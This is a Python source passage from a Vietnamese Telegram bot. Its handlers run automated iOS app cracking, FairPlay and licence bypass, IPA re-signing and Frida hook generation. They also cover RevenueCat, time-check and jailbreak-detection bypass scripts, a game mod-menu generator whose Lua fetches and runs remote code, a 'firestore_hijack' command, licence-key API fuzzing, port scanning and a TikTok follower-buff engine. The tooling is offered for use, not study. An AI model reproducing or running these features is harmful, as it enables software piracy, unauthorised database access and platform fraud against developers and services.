        await card.step(88, "gửi zip + diff…")
        await send_html(chat,
                        f"✅ Đã sửa <b>{len(res['changed'])}</b> file · "
                        f"<b>{len(res['failed'])}</b> lỗi\n"
                        + "\n".join(f"• <code>{html_escape(c['file'])}</code>"
                                    for c in res["changed"][:15]))
        await send_doc(chat, Path(res["out_zip"]), "📦 Zip đã vá")
        await send_doc(chat, Path(res["diff_path"]), "📄 Diff từng file")
        await card.finish("✅ Srcpatch xong")
        return

    if op == "integrate":
        await integrate_repo(card, task)
        return

    if op == "pack":
        request = str(p.get("request") or "")
        await card.step(15, "AI chia file…")
        data = await llm_json(
            f'Yêu cầu đóng gói code: {request}\n'
            'Trả JSON {"name":"ten","files":[{"path":"a/b.py","content":"..."}],"readme":"..."}',
            system="Chỉ trả JSON, code đầy đủ chạy được, không markdown.",
            max_tokens=6000,
        )
        name = slugify(str(data.get("name") or "pack"))
        root = user_dir(uid) / "packs" / f"{name}_{int(time.time())}"
        written = write_files(root, [f for f in (data.get("files") or []) if f.get("path")])
        if data.get("readme"):
            (root / "README.md").write_text(str(data["readme"]), "utf-8")
        await card.step(80, f"zip {len(written)} file…")
        pack = zip_tree(root, user_dir(uid) / f"{name}.zip")
        await send_doc(chat, pack, f"📦 {name} ({len(written)} file)")
        await card.finish("✅ Đóng gói xong")
        return

    if op == "make_mod":
        name = str(p.get("name") or "mod")
        desc = str(p.get("desc") or "")
        await card.step(20, f"AI dựng mod menu {name}…")
        files = {}
        if llm_available():
            with contextlib.suppress(Exception):
                data = await llm_json(
                    f"Tạo mod menu tên '{name}', chức năng: {desc}.\n"
                    'Trả JSON {"files":[{"path":"menu.lua","content":"..."}]}. '
                    "Bắt buộc: script Lua cho executor (menu toggle + các chức năng), "
                    "bản C++ DLL (nếu phù hợp), README.md hướng dẫn build/inject. Code đầy đủ.",
                    system="Chỉ JSON. Code chạy được, không giải thích ngoài JSON.",
                    max_tokens=6000,
                )
                for item in data.get("files") or []:
                    with contextlib.suppress(Exception):
                        files[str(item["path"])] = str(item["content"])
        if not files:
            files = {
                "menu.lua": f"-- {name}\n-- {desc}\nlocal lib = loadstring(game:HttpGet('https://raw.githubusercontent.com/your/lib/main/lib.lua'))()\n"
                            f"local w = lib:Window('{name}')\nw:Toggle('Enable', {{Default=false}}, function(v) _G.Enabled = v end)\n",
                "README.md": f"# {name}\n{desc}\n\nChạy `menu.lua` bằng executor, hoặc build DLL trong src/.\n",
            }
        root = user_dir(uid) / "mods" / f"{slugify(name, 20)}_{int(time.time())}"
        for rel, content in files.items():
            target = safe_join(root, rel)
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(content, "utf-8")
        pack = zip_tree(root, user_dir(uid) / f"mod_{slugify(name, 20)}.zip")
        await send_doc(chat, pack, f"🧩 {name} — {len(files)} file")
        await card.finish("✅ Mod xong")
        return

    if op == "game":
        pack, note = await game_framework(uid, str(p.get("game") or "game"),
                                          str(p.get("kind") or "esp"), card)
        await send_doc(chat, pack, f"🎮 {note}")
        await card.finish("✅ Khung tool xong")
        return

    if op == "memtool":
        pack, note = await memory_tool_pack(uid, str(p.get("process") or "game.exe"),
                                            str(p.get("module") or ""), card=card)
        await send_doc(chat, pack, f"🧠 {note}")
        await card.finish("✅ Memory tool xong")
        return

    if op == "scan":
        host = str(p.get("host") or "")
        ports = parse_ports(str(p.get("ports") or ""))
        await card.step(20, f"quét {host} · {len(ports)} port…")
        found = await port_scan(host, ports)
        body = (f"🌐 <b>{html_escape(host)}</b> — {len(found)}/{len(ports)} port mở\n"
                + (", ".join(f"<code>{x}</code>" for x in found) if found else "không có port mở"))
        await send_html(chat, body)
        report = user_dir(uid) / f"scan_{slugify(host, 20)}.txt"
        report.write_text(f"{host}\nopen: {found}\nscanned: {len(ports)}\n", "utf-8")
        await card.finish("✅ Quét xong")
        return

    if op == "script":
        text = await write_and_run_script(uid, str(p.get("purpose") or ""),
                                          str(p.get("language") or "python"), card=card)
        await card.step(90, "gửi kết quả…")
        await send_html(chat, truncate(text, 3800))
        await card.finish("✅ Script chạy xong")
        return

    if op == "agent":
        answer = await agent_dispatch(chat, uid, str(p.get("task") or ""), card=card)
        await card.step(96, "gửi kết quả…")
        await send_html(chat, truncate(answer, 3800))
        await card.finish("✅ Agent xong")
        return

    if op == "deb":
        files = p.get("files") or {}
        out = _make_deb(str(p.get("pkg") or "v89.tweak"), files,
                        user_dir(uid) / f"{slugify(str(p.get('pkg') or 'v89'), 20)}.deb")
        await send_doc(chat, out, f"📦 {out.name}")
        await card.finish("✅ Đóng gói deb xong")
        return

    # ══════════════════════════════════════════════════════════════════════
    # 2.5 · AUTO CRACK — một đường chạy cho MỌI cách crack (mục B + C)
    # ══════════════════════════════════════════════════════════════════════
    if op == "autocrack":
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        work = user_dir(uid) / "autocrack" / f"{slugify(ipa.stem)}_{int(time.time())}"
        # ── 2.7: thử VIP AUTO trước (soi app rồi mới hook/patch) ──
        vres = None
        if _vauto is not None:
            await card.step(8, "B1 · soi app (ObjC/symbol/endpoint/FairPlay) rồi tự chọn cách…")
            try:
                vres = await run_blocking(
                    card, _vauto.auto_crack, ipa, work,
                    str(p.get("udid") or ""), str(p.get("mock_host") or ""),
                    int(p.get("port") or 8080), None)
            except Exception:  # noqa: BLE001
                log.exception("vip_auto trong autocrack lỗi — rơi về pipeline cũ")
                vres = None
        if vres and vres.get("ok") and (vres.get("targets") or []):
            await card.step(88, "gộp artifact + báo cáo…")
            await send_html(chat, truncate(vres.get("report") or "", 3400))
            if vres.get("zip") and Path(vres["zip"]).exists():
                await send_doc(chat, Path(vres["zip"]),
                               "📦 VIP AUTO kit (hook đúng đích + mock + báo cáo)")
            if vres.get("artifact") and Path(vres["artifact"]).exists():
                await send_doc(chat, Path(vres["artifact"]), "💊 IPA đã vá + ký")
            await card.finish("✅ Auto crack xong (VIP AUTO)")
            return
        # ── không thấy cổng bản quyền rõ ràng → pipeline cũ quét rộng hơn ──
        if _autocrack is None:
            if vres and vres.get("ok"):
                await send_html(chat, truncate(vres.get("report") or "", 3400))
                await card.finish("✅ Auto crack xong (chỉ phân tích)")
                return
            raise V89Error("thiếu module autocrack.py")
        await card.step(20, "B2 · pipeline rộng: FairPlay / framework / endpoint / hook…")
        res = await run_blocking(
            card, _autocrack.run, ipa, work,
            str(p.get("udid") or ""), str(p.get("mock_host") or ""),
            int(p.get("port") or 8080), str(p.get("mode") or "auto"), True, True)
        if not res.get("ok"):
            raise V89Error(str(res.get("error") or "auto crack lỗi"))
        await card.step(88, "gộp artifact + báo cáo…")
        await send_html(chat, truncate(res.get("report") or "", 3400))
        if res.get("zip") and Path(res["zip"]).exists():
            await send_doc(chat, Path(res["zip"]),
                           "📦 AUTO-CRACK kit (hooks + patch + phân tích + báo cáo)")
        await card.finish("✅ Auto crack xong")
        return

    # ══════════════════════════════════════════════════════════════════════
    # 2.5 · DEEP ANALYZE — phân tích / dịch ngược sâu (mục D)
    # ══════════════════════════════════════════════════════════════════════
    if op == "deepan":
        if _deep is None:
            raise V89Error("thiếu module deeppy.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file — gửi file lên trước")
        work = user_dir(uid) / "deep" / f"{slugify(ipa.stem)}_{int(time.time())}"
        work.mkdir(parents=True, exist_ok=True)
        await card.step(15, "phân tích Mach-O / ObjC / Swift / xref…")
        ana = await run_blocking(card, _deep.analyze, ipa, True, 160)
        if not ana.get("ok"):
            raise V89Error(str(ana.get("error") or "phân tích lỗi"))
        md, js = _deep.report_md(ana), _deep.report_json(ana)
        (work / "BAO_CAO_PHAN_TICH.md").write_text(md, "utf-8")
        (work / "analysis.json").write_text(js, "utf-8")
        out_zip = work / f"DEEP-{slugify(ipa.stem)}_{int(time.time())}.zip"
        with zipfile.ZipFile(out_zip, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.write(work / "BAO_CAO_PHAN_TICH.md", "BAO_CAO_PHAN_TICH.md")
            zf.write(work / "analysis.json", "analysis.json")
        await card.step(85, "gửi báo cáo…")
        await send_html(chat, truncate(md, 3300))
        await send_doc(chat, out_zip, "📦 Báo cáo phân tích sâu (md + json)")
        await card.finish("✅ Deep analyze xong")
        return

    # ══════════════════════════════════════════════════════════════════════
    # 2.7 · VIP AUTO (mục 4) — soi app thật rồi mới hook/patch/ký
    # ══════════════════════════════════════════════════════════════════════
    if op in ("vipauto", "crackvip"):
        if _vauto is None:
            raise V89Error("thiếu module vip_auto.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        udid = str(p.get("udid") or "")
        work = _vip_work(uid, ipa.stem)
        cap = p.get("capture")
        await card.step(15, "B1/5 · soi app: ObjC class, symbol, endpoint, FairPlay…")
        res = await run_blocking(card, _vauto.auto_crack, ipa, work, udid,
                                 str(p.get("mock_host") or ""), int(p.get("port") or 8080),
                                 Path(cap) if cap else None)
        if not res.get("ok"):
            raise V89Error(str(res.get("error") or "vip auto lỗi"))
        await card.step(88, "gửi báo cáo…")
        await send_html(chat, truncate(res.get("report") or "", 3400))
        if res.get("zip") and Path(res["zip"]).exists():
            await send_doc(chat, Path(res["zip"]), "📦 VIP AUTO kit (hook + mock + báo cáo)")
        if res.get("artifact") and Path(res["artifact"]).exists():
            await send_doc(chat, Path(res["artifact"]), "💊 IPA đã vá + ký")
        await card.finish("✅ VIP AUTO xong")
        return

    # ══════════════════════════════════════════════════════════════════════
    # 2.5 · VIP ops dùng được từ router (không cần gõ /keyvip…)
    # ══════════════════════════════════════════════════════════════════════
    if op in ("keyvip", "keyclass", "hookvip", "mockvip", "resignvip",
              "decryptvip", "offsetfix"):
        if _vip is None:
            raise V89Error("thiếu module rekit_vip.py")
        udid = str(p.get("udid") or "")
        work = _vip_work(uid, ipa.stem if ipa else "ipa")

        if op == "keyvip":
            if not ipa or not ipa.exists():
                raise V89Error("chưa có file IPA — gửi file lên trước")
            await card.step(12, "B1 · phân loại key + bóc endpoint…")
            res = await run_blocking(card, _vip.vip_pipeline, ipa, work, udid)
            if not res.get("ok"):
                raise V89Error(str(res.get("error") or "keyvip lỗi"))
            await card.step(85, "gửi báo cáo…")
            await send_html(chat, truncate(res.get("report") or "", 3200))
            if res.get("zip") and Path(res["zip"]).exists():
                await send_doc(chat, Path(res["zip"]), "📦 VIP kit")
            if res.get("patched_ipa") and Path(res["patched_ipa"]).exists():
                await send_doc(chat, Path(res["patched_ipa"]), "💊 IPA đã patch")
            await card.finish("✅ Key VIP xong")
            return

        if op == "keyclass":
            if not ipa or not ipa.exists():
                raise V89Error("chưa có file IPA — gửi file lên trước")
            res = await run_blocking(card, _vip.classify_ipa, ipa, work)
            if not res.get("ok"):
                raise V89Error(str(res.get("error") or "phân loại lỗi"))
            await send_html(chat, "<pre>" + html_escape(
                truncate(res.get("report") or "", 3500)) + "</pre>")
            await card.finish("✅ Xong")
            return

        if op == "hookvip":
            if not ipa or not ipa.exists():
                raise V89Error("chưa có file IPA — gửi file lên trước")
            kit = await run_blocking(card, _vip.build_kit, ipa, work, udid)
            if not kit.get("ok"):
                raise V89Error(str(kit.get("error") or "sinh hook lỗi"))
            hz = Path(kit["kit"]) / "hooks.zip"
            with zipfile.ZipFile(hz, "w", zipfile.ZIP_DEFLATED) as zf:
                for f in (Path(kit["kit"]) / "hooks").glob("*.js"):
                    zf.write(f, f.name)
            await send_doc(chat, hz, "📜 Bộ hook Frida (net/crypto/sig/license/udid)")
            await card.finish("✅ Hook xong")
            return

        if op == "mockvip":
            if not ipa or not ipa.exists():
                raise V89Error("chưa có file IPA — gửi file lên trước")
            port = int(p.get("port") or 8080)
            code = _vip.gen_mock_server(port, None, udid, "", "unknown", ipa.name)
            out = work / "mock_server.py"
            out.parent.mkdir(parents=True, exist_ok=True)
            out.write_text(code, "utf-8")
            await send_doc(chat, out, "🧪 Mock license server")
            await send_html(chat, f"Chạy: <code>python3 {html_escape(out.name)} --port {port}</code>")
            await card.finish("✅ Xong")
            return

        if op == "resignvip":
            if not ipa or not ipa.exists():
                raise V89Error("chưa có file IPA — gửi file lên trước")
            res = await run_blocking(card, _vip.resign_ipa, ipa, work, "", "", "-",
                                     {"get-task-allow": True})
            if not res.get("ok"):
                raise V89Error(str(res.get("error") or "ký lại lỗi"))
            if res.get("artifact") and Path(res["artifact"]).exists():
                await send_doc(chat, Path(res["artifact"]), "✍️ IPA đã ký lại")
            await send_html(chat, truncate(str(res.get("note") or res.get("log") or "xong"), 1500))
            await card.finish("✅ Xong")
            return

        if op == "decryptvip":
            raw = str(p.get("data") or "").strip()
            if not raw:
                raise V89Error("cần blob (base64 hoặc hex) để giải mã")
            blob = b""
            for dec in (lambda x: bytes.fromhex(x),
                        lambda x: base64.b64decode(x + "=" * (-len(x) % 4))):
                try:
                    blob = dec(raw)
                    if blob:
                        break
                except Exception:
                    continue
            if not blob:
                raise V89Error("không decode được blob (không phải hex/base64?)")
            res = await run_blocking(card, _vip.decrypt_blob, blob, [])
            await send_html(chat, "<pre>" + html_escape(
                truncate(json.dumps(res, ensure_ascii=False, indent=1, default=str), 3400)) + "</pre>")
            await card.finish("✅ Xong")
            return

        if op == "offsetfix":
            if not ipa or not ipa.exists():
                raise V89Error("chưa có file — gửi file lên trước")
            off_s = str(p.get("offset") or "")
            if not off_s:
                raise V89Error("cần offset (0x…) để vá")
            where = int(off_s, 0) if off_s.lower().startswith("0x") else int(off_s)
            patch = {"label": "offsetfix", "expect": str(p.get("expect") or ""),
                     "bytes": str(p.get("new_bytes") or "")}
            patch["vaddr" if where >= 0x100000000 else "offset"] = where
            res = await run_blocking(card, _vip.patch_vip, ipa, [patch], work)
            await send_html(chat, truncate(json.dumps(res, ensure_ascii=False, indent=1,
                                                      default=str), 2400))
            await card.finish("✅ Xong")
            return

    # ─── 4.5 · TIKTOK BUFF — engine tik_boost ───
    if op == "tiktok_buff":
        if tik_boost is None:
            raise V89Error("thiếu module tik_boost.py trên server")
        target_user = str(p.get("target") or "").strip().lstrip("@")
        kind = str(p.get("kind") or "follow")
        amount = int(p.get("amount") or 50)
        if not target_user:
            raise V89Error("thiếu username/link TikTok cần buff")
        if amount < 1 or amount > 10000:
            raise V89Error("amount phải trong khoảng 1..10000")

        await card.step(5, f"tik_boost · nạp user + token ({kind})…")
        work = user_dir(uid) / "tiktok" / f"{slugify(target_user)}_{int(time.time())}"
        work.mkdir(parents=True, exist_ok=True)

        log_lines: List[str] = []

        def _log(line: str) -> None:
            log_lines.append(str(line))
            if len(log_lines) > 200:
                del log_lines[: len(log_lines) - 200]

        def _run_engine() -> Dict[str, Any]:
            return tik_boost.run(
                target=target_user, kind=kind, amount=amount,
                log=_log, workdir=str(work),
            )

        await card.step(20, f"đang buff {kind} @{target_user} x{amount}…")
        res = await run_blocking(card, _run_engine)

        await card.step(85, "tổng kết…")
        ok_count = int(res.get("ok") or 0)
        fail_count = int(res.get("fail") or 0)
        lines = [
            f"<b>🎵 TikTok BUFF — {html.escape(kind)}</b>",
            f"target: <b>@{html.escape(target_user)}</b>",
            f"thành công: <b>{ok_count}</b> · thất bại: <b>{fail_count}</b>",
        ]
        for ln in log_lines[-12:]:
            lines.append(f"<code>{html.escape(str(ln)[:160])}</code>")
        await send_html(chat, "\n".join(lines)[:3600])
        csv_path = res.get("csv")
        if csv_path and Path(csv_path).exists():
            await send_doc(chat, Path(csv_path), f"📊 Kết quả buff @{target_user}")
        await card.finish(f"✅ Buff xong @{target_user} ({ok_count} OK / {fail_count} fail)")
        return

    raise V89Error(f"op lạ: {op}")


KIND_HANDLERS["legacy"] = task_legacy


async def _launch_legacy(message: Message, title: str, **payload: Any) -> None:
    await launch(message.chat.id, message.from_user.id, title, "legacy", payload)


# ═══════════════════════════════════════════════════════════════════════════════
# U1 — UNIVERSAL ENGINE (lệnh mới)
# ═══════════════════════════════════════════════════════════════════════════════
async def _u1_need_module(chat_id: int) -> bool:
    if _u1 is None:
        await send_html(chat_id, "❌ thiếu <code>universal.py</code> trên server")
        return False
    return True


async def _u1_send_hook(chat_id: int, path: Path, which: str, caption: str) -> None:
    f = await run_in_thread(_u1.analyze_bundle, path, user_dir(chat_id) / "u1")
    if not f.get("ok"):
        return await send_html(chat_id, f"❌ {f.get('error')}")
    hooks = _u1.gen_hooks(f)
    js = hooks.get(which) or hooks.get("u1_all.js")
    await send_text_as_file(chat_id, js, which, caption + f"\n(runtime: {f['primary_runtime']})")


@dp.message(Command("u1", "universal"))
async def cmd_u1(message: Message) -> None:
    if not await _u1_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if not path:
        return
    uid = message.from_user.id
    work = user_dir(uid) / "u1" / f"{slugify(path.stem)}_{int(time.time())}"
    note = await send_html(message.chat.id,
                           "🧠 <b>U1</b> — phân tích runtime → chọn chiến lược → sinh hook → inject…")
    try:
        res = await run_in_thread(_u1.universal_crack, path, work)
    except Exception as exc:
        log.exception("u1 lỗi")
        return await send_html(message.chat.id, f"❌ U1 lỗi: {exc}")
    if not res.get("ok"):
        return await send_html(message.chat.id, f"❌ {res.get('error')}")
    text = _u1.summarize(res)
    with contextlib.suppress(Exception):
        await note.edit_text(text[:3800])
    await send_doc(message.chat.id, Path(res.get("report", "")), "📄 Báo cáo U1")
    inj = res.get("inject") or {}
    if inj.get("ok") and inj.get("out"):
        await send_doc(message.chat.id, Path(inj["out"]), "📦 IPA đã chèn dylib (ký lại trước khi cài)")
    hooks_dir = work / "hooks"
    if hooks_dir.is_dir():
        zpath = work / "u1_hooks.zip"
        with contextlib.suppress(Exception):
            with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as zf:
                for f in hooks_dir.iterdir():
                    zf.write(f, f.name)
            await send_doc(message.chat.id, zpath, "🎣 hook JS (net/state/antidetect/runtime)")


@dp.message(Command("runtime"))
async def cmd_runtime(message: Message) -> None:
    if not await _u1_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if not path:
        return
    f = await run_in_thread(_u1.analyze_bundle, path, user_dir(message.from_user.id) / "u1")
    if not f.get("ok"):
        return await send_html(message.chat.id, f"❌ {f.get('error')}")
    rows = "\n".join(f"  • {k}: {v['score']} — {', '.join(v['evidence'][:2])}"
                     for k, v in f["runtime_rank"][:6])
    await send_html(message.chat.id,
                    f"🧬 <b>Runtime</b> {f['bundle_id']} v{f['version']}\n"
                    f"chính: <b>{f['primary_runtime']}</b>\n{rows}\n"
                    f"chained={f['chained_fixups']} {f.get('chained_format') or ''} · "
                    f"header_room={f['header_room']}B · "
                    f"fairplay={'BẬT' if f['encrypted'] else 'tắt'}")


@dp.message(Command("u1net"))
async def cmd_u1net(message: Message) -> None:
    if not await _u1_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if path:
        await _u1_send_hook(message.chat.id, path, "hook_net.js", "🌐 Hook mạng 7 tầng + unpin")


@dp.message(Command("u1state"))
async def cmd_u1state(message: Message) -> None:
    if not await _u1_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if path:
        await _u1_send_hook(message.chat.id, path, "hook_state.js", "🗄️ Hook state đa nguồn")


@dp.message(Command("u1anti"))
async def cmd_u1anti(message: Message) -> None:
    if not await _u1_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if path:
        await _u1_send_hook(message.chat.id, path, "hook_antidetect.js",
                            "🛡️ Bypass jailbreak / anti-debug / integrity")


@dp.message(Command("u1inject"))
async def cmd_u1inject(message: Message, command: CommandObject) -> None:
    if not await _u1_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if not path:
        return
    dylib = (command.args or "").strip() or "@executable_path/Frameworks/FridaGadget.dylib"
    work = user_dir(message.from_user.id) / "u1" / f"inj_{int(time.time())}"
    if path.suffix.lower() == ".ipa":
        res = await run_in_thread(_u1.build_patched_ipa, path, work, dylib)
    else:
        res = await run_in_thread(_u1.inject_binary_file, path, dylib,
                                  path.with_suffix(path.suffix + ".u1"))
        if res.get("ok"):
            res["out"] = str(path.with_suffix(path.suffix + ".u1"))
    if not res.get("ok"):
        return await send_html(message.chat.id,
                               f"❌ {res.get('error')}\n↳ dùng không inject: "
                               f"<code>frida -U -f &lt;bundle&gt; -l u1_all.js</code>")
    method = res.get("method") or res.get("inject", {}).get("method")
    await send_doc(message.chat.id, Path(res["out"]), f"💉 chèn bằng {method}")


# ═══════════════════════════════════════════════════════════════════════════════
# U2 — RUNTIME ENGINES (lệnh; nhưng nhắn câu tự do cũng chạy)
# ═══════════════════════════════════════════════════════════════════════════════
async def _u2_need_module(chat_id: int) -> bool:
    if _u2 is None:
        await send_html(chat_id, "❌ thiếu <code>runtime_u2.py</code> trên server")
        return False
    return True


async def _u2_run(message: Message, engines: Optional[List[str]] = None,
                  caption: str = "") -> None:
    if not await _u2_need_module(message.chat.id):
        return
    path = await _need_file(message)
    if not path:
        return
    uid = message.from_user.id
    work = user_dir(uid) / "u2" / f"{slugify(path.stem)}_{int(time.time())}"
    note = await send_html(message.chat.id,
                           f"🧬 <b>U2</b> {caption or 'runtime engines'} — "
                           f"detect runtime → engine → hook…")
    try:
        res = await run_in_thread(_u2.run_u2, path, work, engines)
    except Exception as exc:  # noqa: BLE001
        log.exception("u2 lỗi")
        return await send_html(message.chat.id, f"❌ U2 lỗi: {exc}")
    if not res.get("ok"):
        return await send_html(message.chat.id, f"❌ {res.get('error')}")
    with contextlib.suppress(Exception):
        await note.edit_text(_u2.summarize(res)[:3800])
    with contextlib.suppress(Exception):
        await send_doc(message.chat.id, Path(res["report"]), "📄 Báo cáo U2")
    if res.get("hooks_zip"):
        with contextlib.suppress(Exception):
            await send_doc(message.chat.id, Path(res["hooks_zip"]),
                           "🎣 Hook JS theo runtime (flutter/unity/swift/rn/native)")
    if res.get("patches"):
        with contextlib.suppress(Exception):
            await send_text_as_file(
                message.chat.id, json.dumps(res["patches"], ensure_ascii=False, indent=1),
                "u2_patches.json", f"🩹 {len(res['patches'])} patch gợi ý")


@dp.message(Command("u2"))
async def cmd_u2(message: Message) -> None:
    await _u2_run(message, None, "runtime engines (auto)")


@dp.message(Command("u2flutter"))
async def cmd_u2_flutter(message: Message) -> None:
    await _u2_run(message, ["flutter"], "Flutter engine (Dart AOT)")


@dp.message(Command("u2unity"))
async def cmd_u2_unity(message: Message) -> None:
    await _u2_run(message, ["unity"], "Unity IL2CPP engine")


@dp.message(Command("u2swift"))
async def cmd_u2_swift(message: Message) -> None:
    await _u2_run(message, ["swift"], "Swift metadata engine")


@dp.message(Command("u2hermes"))
async def cmd_u2_hermes(message: Message) -> None:
    await _u2_run(message, ["hermes"], "Hermes / React Native engine")


@dp.message(Command("u2native"))
async def cmd_u2_native(message: Message) -> None:
    await _u2_run(message, ["native"], "Native / C++ engine")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.13  LỆNH CŨ — NHÓM REVERSE IPA (8)
# ═══════════════════════════════════════════════════════════════════════════════
# [CRACK-REMOVED] @dp.message(Command("crack_static"))
async def cmd_crack_static(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await _launch_legacy(message, "💥 Crack static", op="crack_static", path=str(path))


# [CRACK-REMOVED] @dp.message(Command("inject_frida"))
async def cmd_inject_frida(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await _launch_legacy(message, "💉 Inject Frida", op="inject_frida", path=str(path))


class PatchKeyFlow(StatesGroup):
    old = State()
    new = State()


# [CRACK-REMOVED] @dp.message(Command("patch_key"))
async def cmd_patch_key(message: Message, state: FSMContext) -> None:
    path = await _need_file(message)
    if not path:
        return
    await state.update_data(ipa=str(path))
    await state.set_state(PatchKeyFlow.old)
    await send_html(message.chat.id, "🔑 Nhập <b>key cũ</b> cần thay (gõ /cancel để hủy):")


@dp.message(PatchKeyFlow.old, F.text, ~F.text.startswith("/"))
async def fsm_patch_old(message: Message, state: FSMContext) -> None:
    await state.update_data(old=message.text.strip())
    await state.set_state(PatchKeyFlow.new)
    await send_html(message.chat.id, "🆕 Nhập <b>key mới</b> (ngắn hơn hoặc bằng key cũ):")


@dp.message(PatchKeyFlow.new, F.text, ~F.text.startswith("/"))
async def fsm_patch_new(message: Message, state: FSMContext) -> None:
    data = await state.get_data()
    await state.clear()
    await _launch_legacy(message, "🔨 Patch key", op="patch_key", path=data.get("ipa", ""),
                         old=data.get("old", ""), new=message.text.strip())


# [CRACK-REMOVED] @dp.message(Command("extract_api"))
async def cmd_extract_api(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await _launch_legacy(message, "🕸️ Extract API", op="extract_api", path=str(path))


# [CRACK-REMOVED] @dp.message(Command("frida_rc"))
async def cmd_frida_rc(message: Message) -> None:
    await _send_script(message.chat.id, "frida_rc", gen_revenuecat(),
                       "📜 Frida RevenueCat bypass")


# [CRACK-REMOVED] @dp.message(Command("frida_time"))
async def cmd_frida_time(message: Message) -> None:
    await _send_script(message.chat.id, "frida_time", gen_time_bypass(),
                       "📜 Frida bypass check thời gian")


# [CRACK-REMOVED] @dp.message(Command("frida_full"))
async def cmd_frida_full(message: Message) -> None:
    await _send_script(message.chat.id, "frida_full", gen_full_swiftui(),
                       "📜 Frida full bypass (SSL + @Published + device + log)")


class JsonSpoofFlow(StatesGroup):
    keyword = State()


# [CRACK-REMOVED] @dp.message(Command("frida_json"))
async def cmd_frida_json(message: Message, state: FSMContext) -> None:
    await state.set_state(JsonSpoofFlow.keyword)
    await send_html(message.chat.id,
                    "🔗 Nhập URL/keyword cần chặn (VD <code>/api/verify</code>):")


@dp.message(JsonSpoofFlow.keyword, F.text, ~F.text.startswith("/"))
async def fsm_json_keyword(message: Message, state: FSMContext) -> None:
    await state.clear()
    await _send_script(message.chat.id, "frida_json", gen_json_spoof(message.text.strip()),
                       f"📜 Frida spoof JSON cho {truncate(message.text.strip(), 40)}")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.14  LỆNH CŨ — NHÓM NHÀ MÁY (6)
# ═══════════════════════════════════════════════════════════════════════════════
# [CRACK-REMOVED] @dp.message(Command("make_mod"))
async def cmd_make_mod(message: Message, command: CommandObject) -> None:
    args = (command.args or "").strip().split(maxsplit=1)
    if len(args) < 2:
        return await send_html(message.chat.id, "Dùng: <code>/make_mod &lt;tên&gt; &lt;mô tả&gt;</code>")
    await _launch_legacy(message, f"🧩 Mod {args[0]}", op="make_mod",
                         name=args[0], desc=args[1])


@dp.message(Command("pack"))
async def cmd_pack(message: Message, command: CommandObject) -> None:
    request = (command.args or "").strip() or message.text.replace("/pack", "").strip()
    if not request:
        return await send_html(message.chat.id, "Dùng: <code>/pack &lt;mô tả code cần đóng gói&gt;</code>")
    await _launch_legacy(message, "📦 Pack code", op="pack", request=request)


@dp.message(Command("integrate"))
async def cmd_integrate(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip()
    parts = raw.split(maxsplit=1)
    if len(parts) < 2:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/integrate https://github.com/owner/repo mô tả yêu cầu</code>\n"
            "Bot sẽ clone → AI sửa code → commit + push (cần GITHUB_TOKEN để push).",
        )
    await _launch_legacy(message, f"🔗 Integrate {parts[0][-24:]}", op="integrate",
                         repo=parts[0], instructions=parts[1])


@dp.message(Command("imagine"))
async def cmd_imagine(message: Message, command: CommandObject) -> None:
    prompt = (command.args or "").strip()
    if not prompt:
        return await send_html(message.chat.id, "Dùng: <code>/imagine con mèo phi hành gia</code>")
    status = await bot.send_message(message.chat.id, "🎨 đang vẽ…")
    try:
        url = ("https://image.pollinations.ai/prompt/"
               + urllib_quote(prompt) + "?width=1024&height=1024&nologo=true")
        resp = await run_in_thread(requests.get, url, timeout=90)
        if resp.status_code != 200 or not resp.content:
            raise V89Error(f"HTTP {resp.status_code}")
        path = user_dir(message.from_user.id) / f"imagine_{int(time.time())}.jpg"
        path.write_bytes(resp.content)
        with contextlib.suppress(Exception):
            await bot.delete_message(message.chat.id, status.message_id)
        await bot.send_photo(message.chat.id, FSInputFile(str(path)),
                             caption=f"🎨 {truncate(prompt, 180)}")
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id,
                                        f"❌ Vẽ không được: {truncate(str(exc), 200)}")


def urllib_quote(text: str) -> str:
    from urllib.parse import quote
    return quote(text, safe="")


# [CRACK-REMOVED] @dp.message(Command("firestore"))
async def cmd_firestore(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split()
    if len(args) < 2:
        return await send_html(
            message.chat.id, "Dùng: <code>/firestore &lt;api_key&gt; &lt;project_id&gt; [uid]</code>")
    status = await bot.send_message(message.chat.id, "🔥 đang đánh Firestore…")
    result = await run_in_thread(firestore_hijack, args[0], args[1],
                                 args[2] if len(args) > 2 else "")
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id,
                                    truncate(result, 3900),
                                    disable_web_page_preview=True)


class FuzzFlow(StatesGroup):
    url = State()
    param = State()


# [CRACK-REMOVED] @dp.message(Command("fuzz"))
async def cmd_fuzz(message: Message, command: CommandObject, state: FSMContext) -> None:
    args = (command.args or "").split(maxsplit=1)
    if args:
        url = args[0]
        param = args[1] if len(args) > 1 else "license_key"
        status = await bot.send_message(message.chat.id, "💥 đang fuzz…")
        result = await fuzz_api_async(url, param)
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id,
                                        truncate(result, 3900),
                                        disable_web_page_preview=True)
        return
    await state.set_state(FuzzFlow.url)
    await send_html(message.chat.id, "🌐 Nhập URL API cần fuzz (gõ /cancel để hủy):")


@dp.message(FuzzFlow.url, F.text, ~F.text.startswith("/"))
async def fsm_fuzz_url(message: Message, state: FSMContext) -> None:
    await state.update_data(url=message.text.strip())
    await state.set_state(FuzzFlow.param)
